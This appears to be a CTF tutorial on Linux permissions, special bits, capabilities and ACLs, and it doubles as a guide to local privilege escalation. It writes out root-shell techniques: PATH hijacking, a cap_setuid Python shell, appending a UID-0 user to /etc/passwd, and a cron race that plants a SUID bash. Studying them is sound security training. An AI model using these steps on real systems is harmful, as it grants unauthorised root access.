## File Permissions, Ownership, and Special Bits for CTF

### Why Permissions Are an Attack Surface

The Linux permission model is not just access control — it is a map of privilege boundaries. In CTF, every misconfigured permission is a potential exploit path. Understanding permissions at the bit level lets you answer: *can I read this file, execute this binary, write into this directory, or escalate my privilege through this executable?*

The three special bits — SUID, SGID, sticky — are particularly high-value targets. SUID is one of the most common local privilege escalation vectors in CTF machine challenges.

---

### Underlying Concept: The Permission Bitmask

Every file and directory in a Linux filesystem stores a **mode** — a 16-bit integer in the inode. The lower 12 bits encode permissions and special flags.

$$\text{mode} = \underbrace{\text{SUID}}_{\text{bit 11}} \underbrace{\text{SGID}}_{\text{bit 10}} \underbrace{\text{sticky}}_{\text{bit 9}} \underbrace{\text{rwx}}_{\text{owner}} \underbrace{\text{rwx}}_{\text{group}} \underbrace{\text{rwx}}_{\text{others}}$$

The upper 4 bits encode file type (regular file, directory, symlink, etc.).

In octal notation, the full mode is expressed as up to 4 digits:

$$\underbrace{d_3}_{\text{special}} \underbrace{d_2}_{\text{owner}} \underbrace{d_1}_{\text{group}} \underbrace{d_0}_{\text{others}}$$

So `4755` means: SUID set, owner=rwx, group=r-x, others=r-x.

The kernel checks these bits via the **Discretionary Access Control (DAC)** mechanism every time a process issues a syscall that touches a file (`open`, `execve`, `stat`, `unlink`, etc.).

---

### The Three Standard Permission Bits

Each of the three triplets (owner, group, others) contains three bits:

| Bit | Value | On Files | On Directories |
|---|---|---|---|
| `r` | 4 | Read file contents (`open` with `O_RDONLY`) | List directory contents (`readdir`) |
| `w` | 2 | Write/modify file contents | Create, delete, rename files within |
| `x` | 1 | Execute the file (`execve`) | Traverse (enter) the directory |

**Key distinction for directories:**

- `r` without `x` on a directory: you can see filenames but cannot access them
- `x` without `r` on a directory: you can access files if you know their names, but cannot list them
- `w` without `x` on a directory: write permission is meaningless without traverse

This creates a stealth pattern: a directory with `--x` permissions hides its contents but allows access to known paths. CTF challenges sometimes hide flags this way.

```bash
# Directory with execute only:
chmod 711 /secret_dir
# You cannot: ls /secret_dir  (permission denied)
# You can: cat /secret_dir/flag.txt  (if you know the filename)
```

---

### Reading the Permission String

```
-rwxr-xr--  2  alice  developers  4096  Jun 12 10:00  script.sh
^└──┴──┴──  ^  └───┘  └────────┘
│  u  g  o  │   user    group
│           └── hard link count
└── file type
```

**File type characters:**

| Char | Type |
|---|---|
| `-` | Regular file |
| `d` | Directory |
| `l` | Symbolic link |
| `s` | Socket |
| `p` | Named pipe (FIFO) |
| `b` | Block device |
| `c` | Character device |

**Reading the triplets:**

```
rwxr-xr--
└┬┘└┬┘└┬┘
 │  │  └── others: r-- = 4 = read only
 │  └───── group:  r-x = 5 = read + execute
 └──────── owner:  rwx = 7 = full
```

Octal representation: `754`

---

### Ownership: UID and GID

Every file is owned by exactly one **UID** (user) and one **GID** (group). The kernel stores these as integers in the inode.

```bash
stat flag.txt
# Output includes:
# Uid: ( 1001/ alice)   Gid: (  1002/ developers)
```

**Access decision logic (kernel DAC check):**

The kernel evaluates in strict order — first match wins:

```
1. Is process EUID == file UID?
     → Apply owner (u) bits
2. Is process EGID == file GID? (or supplementary group match?)
     → Apply group (g) bits
3. Otherwise:
     → Apply others (o) bits
```

[Inference] A common misconception: if you own the file but the owner bits deny access, the group bits are *not* checked. The owner check always applies if UID matches, even if it results in less access than the group bits would grant. This is counterintuitive but is how DAC works.

```bash
# Verify your current identity:
id
# uid=1001(alice) gid=1002(developers) groups=1002(developers),1003(sudo)
# Your effective UID, primary GID, and all supplementary groups
```

**CTF implication:** A file owned by group `ctf-players` with permissions `---r--r--` denies the owner but grants group members read access. If you can add yourself to a group (via a misconfiguration), you gain access.

---

### Octal Arithmetic for Permissions

Memorize these combinations — you will read them constantly:

| Octal | Binary | String | Meaning |
|---|---|---|---|
| `0` | `000` | `---` | No access |
| `1` | `001` | `--x` | Execute only |
| `2` | `010` | `-w-` | Write only |
| `3` | `011` | `-wx` | Write + execute |
| `4` | `100` | `r--` | Read only |
| `5` | `101` | `r-x` | Read + execute |
| `6` | `110` | `rw-` | Read + write |
| `7` | `111` | `rwx` | Full access |

Common full modes:

| Mode | String | Typical Use |
|---|---|---|
| `755` | `rwxr-xr-x` | Executables, directories |
| `644` | `rw-r--r--` | Regular files |
| `600` | `rw-------` | Private keys (`~/.ssh/id_rsa`) |
| `777` | `rwxrwxrwx` | World-writable (red flag) |
| `4755` | `rwsr-xr-x` | SUID root binary |
| `2755` | `rwxr-sr-x` | SGID binary |
| `1777` | `rwxrwxrwt` | Sticky world-writable (`/tmp`) |

---

### The Special Bits: SUID, SGID, Sticky

These are stored in the high octet of the mode word. They are the primary privilege escalation surface.

#### SUID — Set User ID on Execution

**Concept:** When a file with SUID is executed, the process's **Effective UID (EUID)** is set to the file owner's UID — not the invoking user's UID.

$$\text{EUID}_{\text{process}} = \text{UID}_{\text{file owner}} \quad \text{(instead of invoking user's UID)}$$

**In the permission string:** The `x` in the owner triplet becomes `s` (or `S` if execute bit is not set — indicating a broken/meaningless SUID).

```
-rwsr-xr-x  →  SUID set, owner execute set   (valid SUID)
-rwSr-xr-x  →  SUID set, owner execute NOT set (broken, does nothing)
```

**Why it exists:** Legitimate use cases include `/usr/bin/passwd` (must write to `/etc/shadow` as root) and `/usr/bin/sudo`.

```bash
ls -la /usr/bin/passwd
# -rwsr-xr-x 1 root root 68208 /usr/bin/passwd
# Runs as root (EUID=0) regardless of who invokes it
```

**CTF Attack Pattern:**

```bash
# 1. Find SUID binaries
find / -perm -4000 -type f 2>/dev/null

# -perm -4000:  the hyphen means "at least these bits set"
#               matches any file with the SUID bit set
# -type f:      regular files only
# 2>/dev/null:  discard permission-denied errors from inaccessible dirs
```

**What to do with a SUID binary:**

```bash
# Check if it's a known binary with GTFOBins exploits:
# https://gtfobins.github.io (consult externally)

# Check what it does:
strings /usr/local/bin/vuln_reader | grep -E "system|exec|fopen|popen|/bin"
# strings extracts printable ASCII sequences — reveals hardcoded paths, calls

# Dynamic tracing:
ltrace /usr/local/bin/vuln_reader    # library call trace
strace /usr/local/bin/vuln_reader    # syscall trace
# Both reveal what files are opened, what commands are executed as root
```

**Example — SUID binary calling `system()` with relative path:**

```c
// Vulnerable SUID binary source (illustrative):
int main() {
    system("cat /etc/flag.txt");
    // Calls cat without absolute path
}
```

```bash
# If PATH is controlled:
export PATH=/tmp:$PATH
echo '/bin/bash' > /tmp/cat
chmod +x /tmp/cat
/usr/local/bin/vuln_suid
# system() resolves "cat" via PATH → executes /tmp/cat → spawns bash as root
```

[Inference] This PATH hijacking technique assumes the binary does not sanitize or reset `PATH` before the `system()` call. Behavior depends on the specific binary.

#### SGID — Set Group ID on Execution

**On files:** When executed, the process's **Effective GID (EGID)** is set to the file's group — not the invoking user's primary GID.

```
-rwxr-sr-x  →  SGID set on executable
```

**On directories:** New files created inside the directory inherit the directory's group, regardless of the creating process's primary GID.

```bash
# Find SGID binaries:
find / -perm -2000 -type f 2>/dev/null

# Find SGID directories:
find / -perm -2000 -type d 2>/dev/null
```

**CTF use:** SGID directories are used in privilege escalation when a group owns sensitive resources. If you can write into a SGID directory whose group owns something interesting, files you create will be owned by that group.

```bash
# Example: /var/local/shared is SGID for group "admin"
# drwxrwsr-x  root  admin  /var/local/shared

# If you can write there, a new file will be group-owned by admin
touch /var/local/shared/backdoor
ls -la /var/local/shared/backdoor
# -rw-r--r--  youruser  admin  backdoor
# Group is admin — if admin group has access to something sensitive, this matters
```

SGID on executables is less common in CTF than SUID but appears in scenarios involving group-privileged operations (e.g., accessing `/dev/tty`, game high-score files, shared project directories).

#### Sticky Bit — Restricted Deletion

**On directories:** Even if a directory is world-writable, users can only delete or rename files they own. Other users cannot delete your files.

**On files:** The sticky bit on files has no effect on modern Linux (historical use was to keep the binary in swap). [Unverified note: some niche systems may still use it differently.]

```
drwxrwxrwt  →  world-writable + sticky (/tmp, /var/tmp)
```

In the permission string: the `x` in the others triplet becomes `t` (or `T` if execute bit is not set).

```bash
ls -la /tmp
# drwxrwxrwt  root  root  /tmp
# t = sticky bit set, others execute set
# T = sticky bit set, others execute NOT set
```

**CTF relevance:** The sticky bit is relevant in two ways:

1. **Race conditions:** You can create files in `/tmp` but not delete other users' files. TOCTOU attacks (Time Of Check To Time Of Use) often target `/tmp`.

2. **Sticky bit absent on a shared directory:** If a world-writable directory lacks the sticky bit, any user can delete any file within it — even if they don't own it. This is exploitable.

```bash
# Find world-writable directories without sticky bit:
find / -type d -perm -0002 -not -perm -1000 2>/dev/null
# -perm -0002:       world-writable bit set
# -not -perm -1000:  sticky bit NOT set
# These directories are deletion-unsafe — any user can remove any file
```

---

### Visual: How Special Bits Appear in Permission Strings

<svg viewBox="0 0 720 320" xmlns="http://www.w3.org/2000/svg" font-family="monospace" font-size="14">
  <!-- Background -->
  <rect width="720" height="320" fill="#1e1e2e" rx="10"/>

  <!-- Title -->
  <text x="360" y="30" fill="#cdd6f4" font-size="15" text-anchor="middle" font-weight="bold">Special Bits in Permission Strings</text>

  <!-- SUID Row -->
  <text x="30" y="75" fill="#a6e3a1" font-weight="bold">SUID</text>
  <text x="120" y="75" fill="#cdd6f4">-</text>
  <!-- owner -->
  <text x="135" y="75" fill="#f38ba8">r</text>
  <text x="149" y="75" fill="#f38ba8">w</text>
  <text x="163" y="75" fill="#fab387" font-weight="bold">s</text>
  <!-- group -->
  <text x="181" y="75" fill="#89dceb">r</text>
  <text x="195" y="75" fill="#585b70">-</text>
  <text x="209" y="75" fill="#89dceb">x</text>
  <!-- others -->
  <text x="227" y="75" fill="#89dceb">r</text>
  <text x="241" y="75" fill="#585b70">-</text>
  <text x="255" y="75" fill="#585b70">-</text>
  <text x="285" y="75" fill="#585b70">→</text>
  <text x="305" y="75" fill="#cdd6f4">'s' in owner x position: SUID set, execute set</text>

  <!-- SUID broken -->
  <text x="30" y="105" fill="#f38ba8" font-size="12">SUID (broken)</text>
  <text x="120" y="105" fill="#cdd6f4">-</text>
  <text x="135" y="105" fill="#f38ba8">r</text>
  <text x="149" y="105" fill="#f38ba8">w</text>
  <text x="163" y="105" fill="#f38ba8" font-weight="bold">S</text>
  <text x="181" y="105" fill="#89dceb">r</text>
  <text x="195" y="105" fill="#585b70">-</text>
  <text x="209" y="105" fill="#89dceb">x</text>
  <text x="227" y="105" fill="#89dceb">r</text>
  <text x="241" y="105" fill="#585b70">-</text>
  <text x="255" y="105" fill="#585b70">-</text>
  <text x="285" y="105" fill="#585b70">→</text>
  <text x="305" y="105" fill="#f38ba8">'S' = SUID set but execute NOT set (ineffective)</text>

  <!-- SGID Row -->
  <text x="30" y="150" fill="#a6e3a1" font-weight="bold">SGID</text>
  <text x="120" y="150" fill="#cdd6f4">-</text>
  <text x="135" y="150" fill="#f38ba8">r</text>
  <text x="149" y="150" fill="#f38ba8">w</text>
  <text x="163" y="150" fill="#f38ba8">x</text>
  <text x="181" y="150" fill="#89dceb">r</text>
  <text x="195" y="150" fill="#585b70">-</text>
  <text x="209" y="150" fill="#fab387" font-weight="bold">s</text>
  <text x="227" y="150" fill="#89dceb">r</text>
  <text x="241" y="150" fill="#585b70">-</text>
  <text x="255" y="150" fill="#585b70">-</text>
  <text x="285" y="150" fill="#585b70">→</text>
  <text x="305" y="150" fill="#cdd6f4">'s' in group x position: SGID set, execute set</text>

  <!-- Sticky Row -->
  <text x="30" y="195" fill="#a6e3a1" font-weight="bold">Sticky</text>
  <text x="120" y="195" fill="#cdd6f4">d</text>
  <text x="135" y="195" fill="#f38ba8">r</text>
  <text x="149" y="195" fill="#f38ba8">w</text>
  <text x="163" y="195" fill="#f38ba8">x</text>
  <text x="181" y="195" fill="#f38ba8">r</text>
  <text x="195" y="195" fill="#f38ba8">w</text>
  <text x="209" y="195" fill="#f38ba8">x</text>
  <text x="227" y="195" fill="#89dceb">r</text>
  <text x="241" y="195" fill="#89dceb">w</text>
  <text x="255" y="195" fill="#fab387" font-weight="bold">t</text>
  <text x="285" y="195" fill="#585b70">→</text>
  <text x="305" y="195" fill="#cdd6f4">'t' in others x position: sticky set, execute set</text>

  <!-- All three -->
  <text x="30" y="240" fill="#a6e3a1" font-weight="bold">All three</text>
  <text x="120" y="240" fill="#cdd6f4">-</text>
  <text x="135" y="240" fill="#f38ba8">r</text>
  <text x="149" y="240" fill="#f38ba8">w</text>
  <text x="163" y="240" fill="#fab387" font-weight="bold">s</text>
  <text x="181" y="240" fill="#89dceb">r</text>
  <text x="195" y="195" fill="#f38ba8">w</text>
  <text x="209" y="240" fill="#fab387" font-weight="bold">s</text>
  <text x="227" y="240" fill="#89dceb">r</text>
  <text x="241" y="240" fill="#89dceb">w</text>
  <text x="255" y="240" fill="#fab387" font-weight="bold">t</text>
  <text x="285" y="240" fill="#585b70">→</text>
  <text x="305" y="240" fill="#cdd6f4">octal: 7777 (theoretical; rarely seen)</text>

  <!-- Legend -->
  <rect x="30" y="265" width="12" height="12" fill="#f38ba8"/>
  <text x="48" y="276" fill="#cdd6f4" font-size="12">owner bits</text>
  <rect x="140" y="265" width="12" height="12" fill="#89dceb"/>
  <text x="158" y="276" fill="#cdd6f4" font-size="12">group/others bits</text>
  <rect x="280" y="265" width="12" height="12" fill="#fab387"/>
  <text x="298" y="276" fill="#cdd6f4" font-size="12">special bit positions</text>
</svg>

---

### `chmod` and `chown`: Modifying Permissions and Ownership

#### `chmod` — Change Mode

```bash
chmod 755 script.sh
# Sets permissions to rwxr-xr-x using absolute octal mode
# 7 = owner: rwx, 5 = group: r-x, 5 = others: r-x

chmod u+x script.sh
# u = user(owner), + = add, x = execute
# Symbolic mode: additive, does not touch other bits

chmod g-w file.txt
# g = group, - = remove, w = write

chmod o=r file.txt
# o = others, = = set exactly to, r = read
# Others get exactly r-- regardless of previous state

chmod a+x script.sh
# a = all (u+g+o), + = add, x = execute

chmod u+s binary
# Sets SUID bit on binary (symbolic)

chmod 4755 binary
# Sets SUID (4) + owner=rwx + group=r-x + others=r-x (absolute octal)

chmod 2755 binary
# Sets SGID (2) + rwxr-xr-x

chmod 1777 /shared
# Sets sticky (1) + rwxrwxrwx (typical for /tmp)

chmod 6755 binary
# Sets both SUID and SGID (6 = 4+2) + rwxr-xr-x
```

#### `chown` — Change Ownership

```bash
chown alice file.txt
# Changes owner to alice, group unchanged

chown alice:developers file.txt
# Changes owner to alice, group to developers

chown :developers file.txt
# Changes only group to developers

chown -R alice:alice /home/alice
# -R: recursive — applies to directory and all contents
```

**CTF note:** You typically cannot `chown` a file to root unless you are root. But if you find a misconfiguration where you can `chown` files in a directory and an SUID binary reads files by predictable paths, you can substitute the target file.

---

### `umask`: Default Permission Mask

`umask` defines which bits are *removed* from the default permissions when a new file or directory is created.

Default permissions before umask:
- Files: `666` (rw-rw-rw-)
- Directories: `777` (rwxrwxrwx)

```bash
umask
# e.g., 0022

# Effective permissions = default AND NOT(umask)
# File:  666 & ~022 = 666 & 755 = 644  (rw-r--r--)
# Dir:   777 & ~022 = 777 & 755 = 755  (rwxr-xr-x)
```

```bash
umask 0000
# Removes no bits — files created with 666, dirs with 777
# In CTF: a process running with umask 0000 creates world-writable files
# If that process writes to a predictable path, you can overwrite it
```

---

### Linux Capabilities: Beyond the Binary Root Model

Capabilities are a finer-grained privilege system. Rather than SUID giving full root (UID 0), capabilities grant specific privileges to a binary.

```bash
getcap -r / 2>/dev/null
# -r: recursive from /
# Lists files with capabilities set

# Example output:
# /usr/bin/python3.10 = cap_setuid+ep
# /usr/bin/ping = cap_net_raw+ep
```

Capability suffixes:
- `e` = effective: active during execution
- `p` = permitted: can be activated
- `i` = inheritable: passed to child processes

**High-value capabilities in CTF:**

| Capability | What It Grants | CTF Exploit |
|---|---|---|
| `cap_setuid` | Set arbitrary UID | Call `os.setuid(0)` to become root |
| `cap_dac_read_search` | Bypass DAC for reads | Read any file regardless of permissions |
| `cap_dac_override` | Bypass all DAC checks | Read/write any file |
| `cap_sys_ptrace` | Trace any process | Read/write `/proc/[pid]/mem` of any process |
| `cap_net_raw` | Raw socket access | Craft packets, ARP poisoning |
| `cap_sys_admin` | Broad admin operations | Mount filesystems, namespace ops |

**Example — `cap_setuid` on Python:**

```bash
getcap /usr/bin/python3
# /usr/bin/python3 = cap_setuid+ep

python3 -c "import os; os.setuid(0); os.system('/bin/bash')"
# os.setuid(0):     set effective UID to 0 (root)
# os.system():      spawn a shell — now running as root
# Works because cap_setuid permits setuid(0) even without SUID bit
```

[Inference] This technique depends on the capability being `+ep` (effective and permitted). Behavior depends on the kernel version and the specific Python binary.

---

### Access Control Lists (ACLs): Extended Permissions

Standard `rwx` permissions allow only one owner and one group. ACLs extend this to grant per-user or per-group permissions on top of standard mode bits.

```bash
getfacl file.txt
# Shows standard permissions AND any ACL entries
# Output:
# user::rw-
# user:bob:r--          ← bob specifically gets read
# group::r--
# mask::r--
# other::---

setfacl -m u:bob:r file.txt
# -m: modify ACL
# u:bob:r: grant user bob read permission

setfacl -m g:ctf-team:rwx /shared/dir
# Grant group ctf-team full access to the directory
```

**CTF detection:** If `ls -la` shows a `+` at the end of the permission string, ACLs are present.

```
-rw-r--r--+  1  alice  staff  flag.txt
                              ^
                              + indicates ACL entries exist
```

```bash
getfacl flag.txt
# May reveal another user or group has been granted access
# Useful when standard permissions look like they should deny you
```

---

### Privilege Escalation via Permissions: CTF Patterns

#### Pattern 1: World-Writable SUID Binary

```bash
find / -perm -4000 -writable 2>/dev/null
# SUID binary that is also writable
# Overwrite it with your own code — it will execute as root

cp /bin/bash /tmp/evil
chmod +s /tmp/evil    # won't work directly, but:
# If you find a writable SUID binary owned by root:
cat /bin/sh > /path/to/writable_suid
# Next execution of that binary runs your /bin/sh as root
```

#### Pattern 2: Writable Script Called by SUID Binary

```bash
# SUID binary /usr/local/bin/runner executes /opt/scripts/run.sh
strings /usr/local/bin/runner | grep ".sh"
# Confirms it calls /opt/scripts/run.sh

ls -la /opt/scripts/run.sh
# -rwxrwxrwx  root  root  run.sh  ← world-writable!

echo '/bin/bash -p' >> /opt/scripts/run.sh
# -p: privileged mode (preserves EUID, does not drop to real UID)
/usr/local/bin/runner
# Executes run.sh as root → spawns root shell
```

#### Pattern 3: Writable `/etc/passwd`

```bash
ls -la /etc/passwd
# -rw-rw-rw-  root  root  /etc/passwd  ← world-writable misconfiguration

# Generate a password hash:
openssl passwd -1 -salt xyz mypassword
# -1: MD5-based hash (not modern, but /etc/passwd accepts it)
# -salt xyz: salt value
# Output: $1$xyz$hashedvalue

# Append a new root-equivalent user:
echo 'pwned:$1$xyz$hashedvalue:0:0:root:/root:/bin/bash' >> /etc/passwd
# UID 0, GID 0 → root equivalent
su pwned   # switch to the new user with your password
```

#### Pattern 4: SGID Directory and Group-Readable Secrets

```bash
# /var/secrets/ is owned by group "secret-keepers" and is SGID
ls -la /var/secrets/
# drwxrws---  root  secret-keepers  /var/secrets/

id
# uid=1001(ctf) gid=1001(ctf) groups=1001(ctf),1005(secret-keepers)
# You are in the group!

ls /var/secrets/
cat /var/secrets/flag.txt
```

#### Pattern 5: Sticky Bit Missing — File Deletion Race

```bash
# /shared lacks sticky bit:
# drwxrwxrwx  root  root  /shared

# You can delete any file in /shared, even if you don't own it
# A root-owned cron job writes /shared/config.sh and executes it
# Race: delete config.sh, create your own config.sh before cron reads it

rm /shared/config.sh
echo '#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash' > /shared/config.sh
chmod +x /shared/config.sh
# When cron executes config.sh as root, it creates a SUID bash copy
/tmp/rootbash -p
# -p: do not reset EUID — preserves root EUID
```

---

### `stat` Deep Dive: Reading All File Metadata

```bash
stat /usr/bin/passwd
# File: /usr/bin/passwd
# Size: 68208          Blocks: 136        IO Block: 4096   regular file
# Device: 8,1          Inode: 131073      Links: 1
# Access: (4755/-rwsr-xr-x)  Uid: (    0/    root)   Gid: (    0/    root)
# Access: 2024-06-10 08:22:01.000000000
# Modify: 2024-03-15 12:00:00.000000000
# Change: 2024-03-15 12:00:00.000000000
```

Fields:
- `Access (4755/-rwsr-xr-x)`: octal + string mode; `4` prefix confirms SUID
- `Uid/Gid`: numeric and symbolic owner/group
- `Links`: hard link count; if >1, another filename points to the same inode
- `atime`: last read — touching this can be evidence of access in forensics
- `mtime`: last content modification
- `ctime`: last metadata change (including permission changes)

**CTF forensics note:** `ctime` updates when permissions are changed. If a file has a `ctime` much more recent than `mtime`, its permissions were modified after the content was last written — a possible indicator of tampering.

---

### Mermaid: Permission Check Decision Flow

```mermaid
flowchart TD
    A[Process requests file access] --> B{Is EUID == 0?\nroot?}
    B -- Yes --> Z[Access granted unconditionally]
    B -- No --> C{EUID == file UID?}
    C -- Yes --> D[Apply OWNER bits\nr/w/x of owner triplet]
    C -- No --> E{EGID or any supplementary\ngroup == file GID?}
    E -- Yes --> F[Apply GROUP bits\nr/w/x of group triplet]
    E -- No --> G[Apply OTHERS bits\nr/w/x of others triplet]
    D --> H{Required bit set?}
    F --> H
    G --> H
    H -- Yes --> I[Syscall proceeds]
    H -- No --> J[EACCES returned\nPermission denied]
```

---

### Quick Reference: CTF Permission Enumeration Commands

```bash
# Find all SUID files
find / -perm -4000 -type f 2>/dev/null

# Find all SGID files
find / -perm -2000 -type f 2>/dev/null

# Find both SUID and SGID
find / -perm /6000 -type f 2>/dev/null
# /6000: slash prefix means "any of these bits" — matches SUID OR SGID

# World-writable files (excluding /proc and /sys)
find / -perm -0002 -type f \
  -not -path "/proc/*" \
  -not -path "/sys/*" 2>/dev/null

# World-writable directories without sticky bit
find / -type d -perm -0002 -not -perm -1000 2>/dev/null

# Files writable by current user
find / -writable -type f 2>/dev/null | grep -v proc | grep -v sys

# Files owned by current user's group
find / -group $(id -gn) -type f 2>/dev/null

# Capabilities
getcap -r / 2>/dev/null

# Files with ACLs (look for + in ls output, then inspect)
getfacl <file>
```

---

**Related Topics**

- Linux capabilities deep dive: full capability set (`CAP_*`), ambient capabilities, capability-aware exploit patterns
- `sudo` misconfiguration: `sudo -l`, wildcard abuse, `NOPASSWD` entries, `env_keep` and LD_PRELOAD
- Cron job privilege escalation: writable scripts, PATH injection via cron environment, wildcard expansion in `tar`/`chown`
- SUID binary exploitation: PATH hijacking, library hijacking via `LD_PRELOAD`, symlink attacks
- `/etc/shadow` format and hash cracking with hashcat
- Namespace-based permissions: user namespaces, UID remapping, container escapes
- TOCTOU (Time of Check to Time of Use) race conditions targeting `/tmp` and world-writable directories
- `pwnkit` / CVE-2021-4034 class vulnerabilities: SUID `pkexec` and polkit abuse patterns
- NFS `no_root_squash` misconfiguration: mounting remote shares and creating SUID binaries
- AppArmor and SELinux: mandatory access control as a counter to DAC bypass